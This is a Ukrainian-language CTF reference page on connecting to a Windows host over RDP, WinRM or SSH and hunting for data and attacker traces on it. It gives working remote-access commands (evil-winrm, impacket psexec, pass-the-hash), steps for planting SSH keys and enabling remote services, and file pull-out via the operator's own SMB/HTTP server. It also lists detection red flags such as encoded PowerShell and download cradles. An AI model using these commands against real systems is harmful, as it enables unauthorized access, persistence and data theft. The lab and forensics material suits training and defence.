# 🪟 WINDOWS / RDP — підключення без лагів і пошук даних

Для завдань «дається Windows-машина по RDP, знайди на ній купу даних». Remmina часто лагає — нижче
легші способи керувати з терміналу.

> **Швидко:** `ctf web` → вкладка **Connect** — вводиш IP/user/pass, воно саме сканує порти, перевіряє
> WinRM/SSH/RDP і дає готову команду + кнопку «відкрити шел». Нижче — те саме руками.
>
> А самі CTF-задачі («знайти злий процес», «знайти файл», «IP зловмисника» тощо) з готовими командами —
> у `ctf web` → вкладка **Tasks**. Ця сторінка: як підключитися + довідка, коли що застосовувати.

---

## Варіант A (рекомендований для «знайти дані»): без GUI, через шелл

Якщо є креди (логін/пароль або хеш), **GUI взагалі не потрібен** — бери консоль і шукай командами.
Це швидше за будь-який RDP.

> **А якщо ні WinRM, ні SSH не відкриті — лише RDP?** Команди нижче (evil-winrm/impacket) потребують
> вже відкритого сервісу. Якщо порти закриті — зайди по RDP і **підніми сервіс сам**: див. розділ
> **«Підняти SSH на хості»** нижче (`Add-WindowsCapability` для SSH або `Enable-PSRemoting` для WinRM).

```bash
# WinRM (порт 5985/5986) — найзручніший інтерактивний шелл:
evil-winrm -i TARGET -u user -p 'password'
#   всередині: upload file ; download file ; menu

# Impacket (порт 445), якщо WinRM закритий:
impacket-psexec   user:'password'@TARGET     # SYSTEM, галасливо
impacket-wmiexec  user:'password'@TARGET     # тихіше, напів-інтерактивно
impacket-smbexec  user:'password'@TARGET

# Pass-the-Hash (пароля нема, є NTLM-хеш):
evil-winrm -i TARGET -u user -H <NThash>
impacket-wmiexec -hashes :<NThash> user@TARGET

# Перевірити що працює й зібрати швидкий факт:
netexec smb TARGET -u user -p 'password' --shares
netexec winrm TARGET -u user -p 'password'
```

## Варіант B: легкий RDP-клієнт замість Remmina — `xfreerdp`

`xfreerdp` вантажить менше за Remmina, і лаги прибираються прапорцями. Бінарник може називатися
`xfreerdp` або `xfreerdp3` (FreeRDP 2/3) — прапорці ті самі; якщо його нема, встанови пакет `freerdp`.

```bash
# базове підключення:
xfreerdp /v:TARGET /u:user /p:'password' /cert:ignore +clipboard /dynamic-resolution

# ПРОТИ ЛАГІВ — вимкнути всю красу й стиснути трафік:
xfreerdp /v:TARGET /u:user /p:'password' /cert:ignore +clipboard \
  /network:modem -themes -wallpaper -aero -window-drag -menu-anims -fonts \
  /bpp:16 /compression
```
- `/network:modem` — профіль для повільного каналу (сам вимикає анімації).
- `/bpp:16` — 16-бітний колір (менше даних).
- `-wallpaper -themes -aero …` — прибрати візуальні ефекти (головна причина лагів).
- `/drive:loot,/tmp/loot` — підмонтувати свою теку, щоб забирати файли «перетягуванням».
- `+clipboard` — спільний буфер обміну (спільний буфер між твоєю машиною і Windows).

> Якщо лагає все одно — причина зазвичай у мережі/VPN, не в клієнті. Тоді **Варіант A** (шелл)
> надійніший: текст летить швидко навіть на поганому каналі.

---

## Проблема: не копіюється текст НА хост через RDP

Класична біда RDP. По черзі:

1. **Клієнт має дозволити буфер.** У `xfreerdp` — прапорець `+clipboard` (вже є в командах вище).
   У Remmina — у налаштуваннях підключення ввімкни «Share clipboard» / «Спільний буфер».
2. **На хості помер `rdpclip.exe`.** Найчастіша причина, коли буфер «раптом перестав». Перезапусти
   його **в сесії на хості** (cmd/PowerShell) — після цього копіпаст в обидва боки оживає, без переконекту:

```cmd
taskkill /im rdpclip.exe /f
rdpclip.exe
```

3. **Якщо буфер усе одно не йде — обійди його.** Текст/файли на хост і без clipboard:
   - **Спільна тека (найзручніше):** `xfreerdp … /drive:share,/tmp/share` → на хості зʼявляється
     диск «share», кидаєш туди файл зі свого боку.
   - **SMB зі своєї машини:** у себе `impacket-smbserver pub /tmp/share -smb2support`, на хості
     `copy \\ТВІЙ_IP\pub\file C:\Temp\` або `net use \\ТВІЙ_IP\pub`.
   - **HTTP зі своєї машини:** у себе `python3 -m http.server 80`, на хості
     `powershell -c "iwr http://ТВІЙ_IP/file -OutFile C:\Temp\file"`.
   - **Короткий рядок:** збережи у файл і завантаж через `iwr`, бо вручну набирати довге — марудно.
4. **Радикальне рішення — не використовувати RDP для вводу.** Якщо є WinRM/SSH (Варіант A), у тебе
   звичайний термінал на своїй машині → **копіпаст працює нативно**, проблема зникає. Для «знайти і ввести
   як прапор» шелл узагалі зручніший за GUI.

---

## Підняти SSH на хості (щоб отримати шелл замість GUI)

Коли по цілі лише RDP, а ти **адмін** у сесії — підніми SSH (або WinRM) прямо на хості. Тоді
заходиш звичайним `ssh` зі своєї машини, шелл нормальний, **копіпаст працює нативно в обидва боки**.
Відкривай PowerShell **від імені адміністратора** (Пуск → PowerShell → ПКМ → Run as administrator).

### WinRM чи SSH — коротко про різницю

| | WinRM | SSH |
|---|---|---|
| Порт | 5985 (HTTP) / 5986 (HTTPS) | 22 |
| Рідний для Windows | так (вбудований) | ні (опційний компонент) |
| Увімкнути **офлайн** | ✅ `Enable-PSRemoting -Force` | ❌ FoD треба інтернет (або portable) |
| Зайти зі своєї машини | `evil-winrm` / `netexec` | звичайний `ssh` |
| Pass-the-Hash (без пароля) | ✅ `-H <hash>` | ❌ лише пароль/ключ |
| Який шелл | PowerShell | cmd або PowerShell |
| Копіпаст з твого терміналу | нативний (у твоєму терміналі) | нативний (у твоєму терміналі) |
| Тип шелу | обгортка з власним prompt | справжній PTY (звичніший) |
| Багато сесій | так | так |

**Копіпаст нативний в ОБОХ** — бо шелл крутиться у твоєму локальному терміналі, а не в RDP-вікні; проблема
буфера (`rdpclip`) стосується лише GUI. Різниця не в копіпасті, а в «повноцінності» термінала: `ssh` —
справжній PTY (стрілки/таб/редагування рядка), `evil-winrm` — обгортка, але вставка тексту працює так само.

**WinRM** — рідний для Windows протокол керування (SOAP поверх HTTP, auth — Windows NTLM/Kerberos,
тому ті самі креди й PtH); дає PowerShell-сесію й **вмикається без інтернету**. **SSH** — універсальний,
дає трохи зручніший «справжній» термінал, але **сервер треба доставити** (інтернет або portable).
Нема інтернету на хості → бери **WinRM**. Хочеш максимально звичний термінал і є як поставити → **SSH**.

> **Спершу перевір, що вже відкрито** (`netexec winrm/smb TARGET -u user -p pass` або вкладка Connect):
> якщо WinRM(5985)/SSH(22) вже живі — цей розділ не потрібен, одразу `evil-winrm`/`ssh` (Варіант A вгорі).
> Піднімати сервіс треба **лише коли відкритий тільки RDP(3389)** і ти адмін.

### Варіант 1 — OpenSSH з компонентів Windows (якщо хост має інтернет / FoD)

```powershell
# 0) чи доступний компонент:
Get-WindowsCapability -Online | Where-Object Name -like 'OpenSSH.Server*'
# 1) встановити сервер:
Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0
# 2) запустити + автозапуск:
Start-Service sshd
Set-Service -Name sshd -StartupType Automatic
# 3) дозволити порт 22 у фаєрволі (інсталятор зазвичай додає — переконайся):
New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22
# 4) (опц.) зробити шелл за замовчуванням PowerShell, а не cmd:
New-ItemProperty -Path "HKLM:\SOFTWARE\OpenSSH" -Name DefaultShell -Value "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -PropertyType String -Force
# 5) перевірити, що слухає:
Get-Service sshd ; Get-NetTCPConnection -LocalPort 22 -State Listen
```

### Варіант 2 — portable OpenSSH (хост БЕЗ інтернету, частий кейс на CTF)

`Add-WindowsCapability` без інтернету впаде. Тоді візьми `OpenSSH-Win64.zip` (PowerShell/Win32-OpenSSH,
завантаж **наперед**), залий на хост (через `/drive`, SMB або HTTP — див. блок про буфер вище):

```powershell
Expand-Archive C:\Temp\OpenSSH-Win64.zip -DestinationPath C:\
powershell -ExecutionPolicy Bypass -File C:\OpenSSH-Win64\install-sshd.ps1
New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22
Start-Service sshd ; Set-Service sshd -StartupType Automatic
```

### Варіант cmd (якщо PowerShell недоступний, сервіс уже встановлений)

```cmd
sc query sshd
net start sshd
sc config sshd start= auto
netsh advfirewall firewall add rule name="sshd" dir=in action=allow protocol=TCP localport=22
```

### Зайти по SSH і (опц.) ключ замість пароля

```bash
ssh Administrator@TARGET            # пароль; Connect-вкладка теж побачить 22 і дасть команду
```
Вхід по ключу для **адмінів** кладеться НЕ в `~/.ssh`, а у
`C:\ProgramData\ssh\administrators_authorized_keys` (права: лише Administrators+SYSTEM).
На хості (PowerShell від адміна):

```powershell
$k = 'ssh-ed25519 AAAA...твій_публічний_ключ'
$f = "$env:ProgramData\ssh\administrators_authorized_keys"
Set-Content $f $k -Encoding ascii
icacls $f /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F"
```

### Альтернатива — WinRM (вмикається БЕЗ інтернету)

Якщо SSH-компонента нема, а інтернету на хості теж — WinRM піднімається локально й одразу:

```powershell
Enable-PSRemoting -Force          # вмикає WinRM (порт 5985) без інтернету
```
Тоді зі своєї машини: `evil-winrm -i TARGET -u Administrator -p 'password'`.

---

# CTF-задачі на хості

Самі завдання («знайти злий процес», «знайти файл», «хто і звідки зайшов» тощо) з готовими командами —
у `ctf web` → вкладка **Tasks**. Нижче — довідка до них: коли що застосовувати, таблиці ознак, на що дивитися.

## Пошук даних на хості → Tasks → *Hunt for data*

Коли ти в шеллі (evil-winrm/psexec) або у вікні RDP відкрила PowerShell/cmd. Шукай файли за іменем,
за вмістом (аналог `grep -r` через `Select-String`), за часом зміни (нещодавні — часто те, що поклали
під завдання); дивись реєстр (autologon, PuTTY) та історію PowerShell (часто містить паролі/команди).
PowerShell потужніший за cmd; якщо PowerShell недоступний — ті самі ідеї через `dir /s`, `where`, `findstr`.

Якщо витягла `.evtx` до себе — розбирай набором без Windows:

```bash
python3 $KIT/tools/evtx.py Security.evtx --logons        # події входу
python3 $KIT/tools/evtx.py System.evtx --id 7045 --stats # встановлення сервісів
```

---

## Знайти «злий» процес → Tasks → *Find the evil process*

Типове завдання: на машині працює шкідливий процес, треба знайти й назвати його. Головне — **бачити
не лише імʼя, а шлях, батька і командний рядок**. Звичайний `tasklist` цього не дає — бери WMI/CIM.

> **Швидко:** `ctf web` → вкладка **Процеси**. Виконай на хості команду збору (з `ConvertTo-Csv`),
> встав вивід — воно підсвітить підозрілі за цими ж прапорцями й покаже, **хто кого запустив**
> (ланцюжок батько→дитина). Детерміновано, без ШІ; це ранжування підозри, не оракул.

### Як відрізнити злий від нормального — червоні прапорці

| Ознака | Нормально | Підозріло |
|---|---|---|
| **Шлях** | `C:\Windows\System32\svchost.exe` | той самий `svchost.exe`, але з `\Temp`, `\Users`, `\AppData`, `\ProgramData` |
| **Імʼя** | `svchost.exe`, `lsass.exe`, `csrss.exe` | майже-такі: `svch0st`, `scvhost`, `lsas.exe`, `csrsss` (одруківки) |
| **Батько** | `svchost` ← `services.exe`; `lsass` ← `wininit` | системне імʼя, а батько — `explorer.exe`, `cmd`, `powershell`, Office |
| **Командний рядок** | службові ключі | `-enc <base64>`, `-nop -w hidden`, `IEX`, `DownloadString`, URL, `certutil -urlcache` |
| **Підпис** | Valid (Microsoft) | NotSigned / HashMismatch |
| **Розташування/час** | давно встановлене | свіжостворене в `%TEMP%`, дивне імʼя типу `a.exe`, `svc123.exe` |
| **Мережа** | очікувані сервіси | listen на дивному порту / конект на зовнішній IP |

> Швидке правило: візьми системне імʼя (`svchost`, `lsass`, `services`, `winlogon`, `csrss`) і спитай
> себе — **чи з правильного воно шляху і чи правильний у нього батько?** 90% «злих процесів» —
> це або системне імʼя не з того місця, або одруківка в імені, або PowerShell з `-enc`.

Персистентність — звідти процес і береться: Run-ключі реєстру, служби з дивним шляхом бінарника
(`Temp`/`Users`/`AppData`/`.ps1`), заплановані задачі.

### Професійний інструмент — Sysinternals (поклади в офлайн-арсенал)

`procexp64.exe` (Process Explorer) — дерево процесів, підпис, командний рядок, мережа в одному вікні;
`autoruns64.exe` — усі точки автозапуску; `sigcheck.exe` — перевірка підписів; `tcpview.exe` — хто
на мережі. Завантаж Sysinternals Suite наперед і залий на хост через `/drive` або HTTP.
У Process Explorer підсвічені: фіолетовий = упакований (часто зло), без підпису = перевір окремо.

---

## IP зловмисника та час його входу → Tasks → *Attacker IP + logon time*

Головне джерело — журнал **Security**. Ключові події:

| Event ID | Що це |
|---|---|
| **4624** | успішний вхід — акаунт, тип, **джерельний IP** (`IpAddress`), час, LogonId |
| **4625** | НЕвдалий вхід (брутфорс) — теж із джерельним IP |
| **4634 / 4647** | вихід (для тривалості сесії по LogonId) |
| **4672** | вхід із адмін-правами |
| **4688** | створення процесу (що запускали; з CommandLine, якщо ввімкнено) + SubjectLogonId |
| **1102** | журнал аудиту очищено (зловмисник замітає сліди) |

Типи входу (`LogonType`): **2**=консоль, **3**=мережа (SMB/WinRM), **10**=RDP, 7=розблокування,
8=мережа відкритим паролем, 5=сервіс.

Логіка: зловмисник — вхід із чужого IP (часто Type 3 або 10), його **час входу = поле Time** того 4624.
Входів багато → фільтруй за акаунтом або IP, **не бери найсвіжіший**. Щоб звʼязати команду з IP:
підозрілий процес у 4688 → візьми `SubjectLogonId` → той самий LogonId у 4624 → його `IpAddress`.
Якщо входу по логіну не було (RCE через діру) — IP шукай у RDP-логах (**1149**), WinRM/PowerShell
(**4104**) або логах веб-сервера (`C:\inetpub\logs\...`), не в Security.

Офлайн, якщо витягла `.evtx` до себе: `python3 $KIT/tools/evtx.py Security.evtx --logons` (входи 4624 + IP/час),
`--id 4688` (процеси/команди), `--id 4625` (джерела брутфорсу).

---

## Знайти спеціальний файл → Tasks → *Find a special file*

Шукай за іменем/розширенням, за вмістом (`Select-String`), за часом (нещодавно створені/змінені — те,
що «підкинули» під завдання). Типові схованки: автозапуск, тимчасові теки, корзина, альтернативні
потоки (ADS — приховане «в хвості» файлу).

---

## Знайти файл, який записав/змінив процес → Tasks → *Find a file a process wrote*

Windows не зберігає «хто записав цей файл» у самому файлі. Тому дивись двома шляхами:

- **(A) за часом/місцем** — де і коли зʼявився файл: таймлайн нещодавніх змін (`LastWriteTime`),
  журнал змін NTFS (`fsutil usn readjournal` — точний файл + час + причина, але без PID).
- **(B) за процесом** — хто його тримає/писав: `handle64` (Sysinternals — хто тримає файл / які файли
  тримає процес), Resource Monitor (Disk → Disk Activity), **Procmon** (головний інструмент: фільтр за
  шляхом + `WriteFile`/`CreateFile`; capture увімкни **до** події), Sysmon (Id 11 = FileCreate, якщо стоїть).

Типові місця, де лишають файли: `%TEMP%`, `%APPDATA%`, `%LOCALAPPDATA%`, `C:\Windows\Temp`,
`C:\ProgramData`, `C:\Users\Public`, автозапуск, корзина, Downloads, плюс ADS.
Перевір знайдений файл: часові мітки (timestomp — якщо Create пізніше за Write, підозра),
`Zone.Identifier` (звідки завантажено), підпис (`Get-AuthenticodeSignature`), хеш (`Get-FileHash`).

> Зв'язка з «злим процесом»: знайшла підозрілий PID (вкладка **Процеси**) → `handle64 -p <PID>`
> покаже, які файли він відкрив/пише; а його `CommandLine`/cwd підкаже, **куди** саме.

---

## Забрати знайдене до себе → Tasks → *Exfil the loot*

З evil-winrm — вбудований `download`. Інакше підніми у себе SMB (`impacket-smbserver`) або HTTP
(`python3 -m http.server`) і скопіюй/залий файл з хоста (`copy … \\IP\share\`, `Invoke-WebRequest`,
`Invoke-RestMethod -Method Put`).

> Якщо RDP-завдання не дає кредів, а треба саме увійти — дивись privesc/AD у
> [`../koth/koth_handbook_windows.md`](../koth/koth_handbook_windows.md).
